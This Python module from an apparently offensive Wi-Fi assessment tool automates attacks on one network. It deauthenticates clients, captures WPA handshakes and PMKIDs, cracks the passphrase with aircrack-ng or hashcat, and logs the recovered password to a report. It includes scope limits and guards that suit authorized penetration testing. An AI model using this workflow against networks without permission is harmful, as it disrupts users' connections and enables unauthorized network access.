"""Auto-hack flow helpers."""

from __future__ import annotations

from datetime import datetime
import subprocess
import time

from adapters.system_tools import terminate_process
from app.safety import sanitize_filename
from app.services.attacks.capture_guard import CaptureGuard
from app.services.attacks.handshake_engine import pmkid_file_contains_bssid
from attacks.commands import (
    aircrack_check,
    aircrack_crack,
    airodump_capture,
    aireplay_deauth,
    hashcat_crack,
    hcxdumptool_capture,
    hcxpcapngtool_convert,
)
from attacks.parsers import (
    extract_hashcat_password_for_bssid,
    extract_wifi_password,
    has_aircrack_handshake,
)
from wifi.playbook import recommend_assessment


MAX_DEAUTH_CLIENTS = 5
DEAUTH_TIMEOUT_SECONDS = 10
CAPTURE_EVAL_INITIAL_SECONDS = 20.0
CAPTURE_EVAL_MAX_SECONDS = 60.0
PMKID_PHASE_SECONDS = 30.0
CRACK_TIMEOUT_SECONDS = 180
MAX_CAPTURED_OUTPUT_CHARS = 100_000


def _spawn_process(app, command, **kwargs):
    """Start a child; the shared runner owns stdin and session cleanup."""
    # CommandRunner always wires an owned child's stdin to DEVNULL, and the
    # fallback below sets it explicitly, so callers may omit it.
    kwargs.pop("stdin", None)
    runner = getattr(app, "command_runner", None)
    if runner is not None:
        return runner.popen(command, **kwargs)
    return subprocess.Popen(command, stdin=subprocess.DEVNULL, **kwargs)


def _bounded_run(command, *, timeout: float) -> tuple[int, str]:
    """Run a short tool call and retain only the tail of its output."""
    try:
        completed = subprocess.run(command, capture_output=True, text=True, timeout=timeout)
    except subprocess.TimeoutExpired:
        return -1, ""
    stdout = completed.stdout or ""
    if len(stdout) > MAX_CAPTURED_OUTPUT_CHARS:
        stdout = stdout[-MAX_CAPTURED_OUTPUT_CHARS:]
    return completed.returncode, stdout


def _run_pmkid_phase(app, pmkid_pcapng, pmkid_22000, bssid: str, channel: int) -> bool:
    """Run hcxdumptool after airodump has stopped, then verify the target AP."""
    proc = None
    try:
        proc = _spawn_process(
            app,
            hcxdumptool_capture(app.interface_name, pmkid_pcapng, channel),
            stdin=subprocess.DEVNULL,
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
        )
        if proc is None:
            return False
        try:
            proc.wait(timeout=PMKID_PHASE_SECONDS)
        except subprocess.TimeoutExpired:
            pass
    except OSError as exc:
        app.logger.error(f"PMKID phase failed for {bssid}: {exc}")
        return False
    finally:
        terminate_process(proc, timeout=1)

    if not pmkid_pcapng.exists() or pmkid_pcapng.stat().st_size <= 0:
        return False
    try:
        subprocess.run(
            hcxpcapngtool_convert(pmkid_22000, pmkid_pcapng),
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
            timeout=60,
        )
    except (subprocess.TimeoutExpired, OSError):
        return False
    if not pmkid_22000.exists() or pmkid_22000.stat().st_size <= 0:
        return False
    verifier = getattr(app, "_verify_pmkid", None)
    if callable(verifier):
        return bool(verifier(pmkid_22000, bssid))
    return pmkid_file_contains_bssid(pmkid_22000, bssid)


def run_auto_hack_single_network(app, bssid, network, session_dir, wordlist, attack_progress=None):
    """Assess one network for the automated workflow."""
    dump_proc = None

    try:
        if network is None:
            network = {}

        ssid = str(network.get("ssid", "Unknown"))
        channel = 1
        try:
            channel = int(network.get("channel", 1))
        except Exception:
            pass

        clients = set()
        try:
            client_data = network.get("clients", [])
            if client_data:
                clients = set(client_data)
        except Exception:
            pass

        cipher = str(network.get("cipher", "Unknown"))
        playbook = recommend_assessment(
            {"ssid": ssid, "cipher": cipher, "clients": clients, "wps": network.get("wps", False)}
        )
        allow_deauth = not playbook.skip_deauth

        def _report_attack(elapsed: float = 0, detail: str = "") -> None:
            if attack_progress is None:
                return
            with attack_progress["lock"]:
                attack_progress["active"][bssid] = {
                    "ssid": ssid,
                    "elapsed": int(elapsed),
                    "detail": (detail or "")[:72],
                }

        _report_attack(0, "Starting capture (airodump)")
        app.logger.info(f"Starting assessment on {ssid} ({bssid})")

        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        safe_ssid = sanitize_filename(ssid, fallback="network")
        safe_bssid = sanitize_filename(bssid.replace(":", ""), fallback="bssid")
        network_dir = session_dir / f"{safe_ssid}_{safe_bssid}"
        network_dir.mkdir(parents=True, exist_ok=True)

        result = {
            "status_message": "Assessment in progress",
            "handshake_status": "[yellow]Trying",
            "pmkid_status": "[yellow]Trying",
            "password": None,
            "handshake_file": None,
            "pmkid_file": None,
        }

        handshake_file = network_dir / f"handshake_{timestamp}"
        pmkid_file = network_dir / f"pmkid_{timestamp}"
        pmkid_pcapng = pmkid_file.with_suffix(".pcapng")
        pmkid_22000 = pmkid_file.with_suffix(".22000")

        dump_proc = _spawn_process(
            app,
            airodump_capture(
                app.interface_name,
                channel=channel,
                bssid=bssid,
                output_prefix=handshake_file,
            ),
            stdin=subprocess.DEVNULL,
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
        )

        if dump_proc is None:
            app.logger.error(f"Could not start airodump-ng for {ssid} (dry run or spawn failure)")
            result["status_message"] = "[error]Failed to start handshake capture [/]"
            result["handshake_status"] = "[red]Failed"
            result["pmkid_status"] = "[red]Failed"
            return result

        time.sleep(1)
        if dump_proc.poll() is not None:
            app.logger.error(f"Failed to start airodump-ng for {ssid} (code {dump_proc.returncode})")
            result["status_message"] = "[error]Failed to start handshake capture [/]"

        with open(session_dir / "auto_hack_report.txt", "a") as f:
            f.write(f"Assessment on {ssid} ({bssid}) started at {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
            f.write(f"  Channel: {channel}\n")
            f.write(f"  Security: {cipher}\n")
            f.write(f"  Clients: {len(clients)}\n")

        deauth_targets = sorted(str(client) for client in clients)[:MAX_DEAUTH_CLIENTS]
        if deauth_targets and allow_deauth:
            for client in deauth_targets:
                try:
                    subprocess.run(
                        aireplay_deauth(app.interface_name, bssid=bssid, count=5, client=client),
                        stdout=subprocess.DEVNULL,
                        stderr=subprocess.DEVNULL,
                        timeout=DEAUTH_TIMEOUT_SECONDS,
                    )
                except (subprocess.TimeoutExpired, OSError) as exc:
                    app.logger.error(f"Deauth error for {ssid}: {exc}")
            _report_attack(0, "Deauth done; capture phase (typically 3-5 min)")
        elif playbook.skip_deauth:
            _report_attack(0, "Passive capture (deauth skipped by playbook)")
            app.logger.info(f"Skipping deauth for {ssid}: {playbook.reason}")
        else:
            _report_attack(0, "No client MACs; capture phase (typically 3-5 min)")

        min_capture_time = 180
        capture_start_time = time.time()
        handshake_found = False
        pmkid_found = False
        password_found = False
        next_evaluation = 0.0
        evaluation_interval = CAPTURE_EVAL_INITIAL_SECONDS
        next_deauth = 0.0
        app.logger.info(f"Minimum capture time for {ssid}: {min_capture_time} seconds")

        guard = CaptureGuard(app)
        guard.start()
        while True:
            current_time = time.time()
            elapsed_time = current_time - capture_start_time

            # A killed capture tool or a radio that left monitor mode must end
            # the worker instead of it running on for the whole window.
            if dump_proc.poll() is not None:
                result["status_message"] = "[yellow]Capture tool exited[/]"
                app.logger.warning(f"airodump-ng exited early for {ssid}; stopping the worker")
                break
            if guard.lost():
                result["status_message"] = "[red]Adapter changed[/]"
                app.logger.warning(f"Adapter changed during {ssid}: {guard.failure_reason()}")
                break
            if guard.expired():
                result["status_message"] = "[yellow]Scope limit reached[/]"
                app.logger.info(f"Scope time limit reached during {ssid}")
                break

            if elapsed_time < min_capture_time:
                time_remaining = min_capture_time - elapsed_time
                minutes_remaining = int(time_remaining // 60)
                seconds_remaining = int(time_remaining % 60)
                result["status_message"] = f"Assessment in progress - {minutes_remaining:02d}:{seconds_remaining:02d} remaining"
            else:
                result["status_message"] = "Assessment in progress - Finalizing"

            # Light tools (aircrack-ng, hcxpcapngtool) run on a widening interval
            # instead of every loop tick, keeping the radio window predictable.
            if current_time >= next_evaluation:
                next_evaluation = current_time + evaluation_interval
                evaluation_interval = min(evaluation_interval * 2, CAPTURE_EVAL_MAX_SECONDS)

                if not handshake_found:
                    cap_files = list(network_dir.glob(f"{handshake_file.name}*.cap"))
                    if cap_files:
                        _, output = _bounded_run(aircrack_check(cap_files[0]), timeout=30)
                        if has_aircrack_handshake(output):
                            is_valid_handshake = app._verify_handshake(cap_files[0], bssid, ssid)
                            if is_valid_handshake:
                                handshake_found = True
                                result["handshake_status"] = "[green]Captured"
                                result["handshake_file"] = str(cap_files[0])
                                app.logger.info(f"Verified handshake captured for {ssid} after {elapsed_time:.2f} seconds")
                            else:
                                app.logger.warning(f"Potential handshake found but failed verification for {ssid}")
                                result["handshake_status"] = "[yellow]Needs verification"

            if not handshake_found and not pmkid_found and deauth_targets and allow_deauth:
                if current_time >= next_deauth:
                    next_deauth = current_time + 30
                    app.logger.info(f"Sending additional deauth packets for {ssid}")
                    for client in deauth_targets:
                        try:
                            subprocess.run(
                                aireplay_deauth(app.interface_name, bssid=bssid, count=3, client=client),
                                stdout=subprocess.DEVNULL,
                                stderr=subprocess.DEVNULL,
                                timeout=DEAUTH_TIMEOUT_SECONDS,
                            )
                        except (subprocess.TimeoutExpired, OSError) as exc:
                            app.logger.error(f"Deauth error for {ssid}: {exc}")

            if elapsed_time >= min_capture_time and (handshake_found or pmkid_found):
                app.logger.info(f"Early exit for {ssid}: Minimum time reached and data captured")
                break
            if elapsed_time >= 300:
                app.logger.info(f"Maximum capture time reached for {ssid}")
                break

            _report_attack(elapsed_time, result.get("status_message", ""))
            time.sleep(5)

        # Release the radio before the PMKID phase so hcxdumptool and airodump-ng
        # are never active on the same interface at the same time.
        terminate_process(dump_proc, timeout=2)
        dump_proc = None
        # No further radio work once the adapter is gone or the window closed.
        stopped_early = guard.lost() or guard.expired()

        if not pmkid_found and not stopped_early:
            _report_attack(time.time() - capture_start_time, "PMKID phase (hcxdumptool)")
            pmkid_found = _run_pmkid_phase(app, pmkid_pcapng, pmkid_22000, bssid, channel)
            if pmkid_found:
                result["pmkid_status"] = "[green]Captured"
                result["pmkid_file"] = str(pmkid_22000)
                app.logger.info(f"Verified PMKID captured for {ssid}")
            elif pmkid_pcapng.exists() and pmkid_pcapng.stat().st_size > 0:
                result["pmkid_status"] = "[yellow]Needs verification"
                app.logger.warning(f"PMKID data captured but failed verification for {ssid}")

        app.logger.info(f"Capture completed for {ssid} - Handshake: {handshake_found}, PMKID: {pmkid_found}")

        if handshake_found and wordlist:
            _report_attack(time.time() - capture_start_time, "Cracking handshake (aircrack-ng)")
            cap_files = list(network_dir.glob(f"{handshake_file.name}*.cap"))
            if cap_files:
                app.logger.info(f"Attempting to crack handshake for {ssid}")
                _, crack_output = _bounded_run(
                    aircrack_crack(cap_files[0], wordlist), timeout=CRACK_TIMEOUT_SECONDS
                )
                password = extract_wifi_password(crack_output, include_hashcat=False)
                if password:
                    password_found = True
                    result["password"] = password
                    result["status_message"] = "[success]Assessment successful - passphrase recovered."
                    app.logger.info(f"Passphrase recovered from handshake for {ssid}")

        if not password_found and pmkid_found and wordlist:
            _report_attack(time.time() - capture_start_time, "Cracking PMKID (hashcat)")
            if pmkid_22000.exists():
                app.logger.info(f"Attempting to crack PMKID for {ssid}")
                _, crack_output = _bounded_run(
                    hashcat_crack(
                        pmkid_22000,
                        wordlist,
                        mode=22000,
                        workload=0,
                        status=True,
                        potfile_disable=True,
                    ),
                    timeout=CRACK_TIMEOUT_SECONDS,
                )
                password = extract_hashcat_password_for_bssid(crack_output, bssid)
                if password:
                    password_found = True
                    result["password"] = password
                    result["status_message"] = "[success]Assessment successful - passphrase recovered."
                    app.logger.info(f"Passphrase recovered from PMKID for {ssid}")

        if not password_found:
            if handshake_found or pmkid_found:
                result["status_message"] = "[warning]Captured data but could not recover passphrase."
                if wordlist:
                    result["status_message"] += " - Try larger wordlist"
            else:
                result["status_message"] = "[error]Assessment failed - no handshake or PMKID captured."
                result["handshake_status"] = "[red]Failed"
                result["pmkid_status"] = "[red]Failed"

        with open(session_dir / "auto_hack_report.txt", "a") as f:
            f.write(f"Assessment on {ssid} completed at {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
            f.write(f"  Handshake: {'Captured' if handshake_found else 'Failed'}\n")
            f.write(f"  PMKID: {'Captured' if pmkid_found else 'Failed'}\n")
            passphrase = str(result["password"]).replace("\r", " ").replace("\n", " ") if result["password"] else "Not found"
            f.write(f"  Passphrase: {passphrase}\n\n")

        app.logger.info(f"Assessment on {ssid} completed. Passphrase recovered: {password_found}")
        return result

    except Exception as exc:
        error_msg = (
            "Error in _auto_hack_single_network for "
            f"{network.get('ssid', 'Unknown') if isinstance(network, dict) else 'Unknown'}: {str(exc)}"
        )
        app.logger.error(error_msg)
        return {
            "status_message": f"[error]Error: {str(exc)}[/]",
            "handshake_status": "[red]Failed",
            "pmkid_status": "[red]Failed",
            "password": None,
            "handshake_file": None,
            "pmkid_file": None,
        }
    finally:
        # ``guard`` only exists once the capture phase started.
        if guard := locals().get("guard"):
            guard.stop()
        if attack_progress is not None:
            with attack_progress["lock"]:
                attack_progress["active"].pop(bssid, None)
        terminate_process(dump_proc, timeout=1)
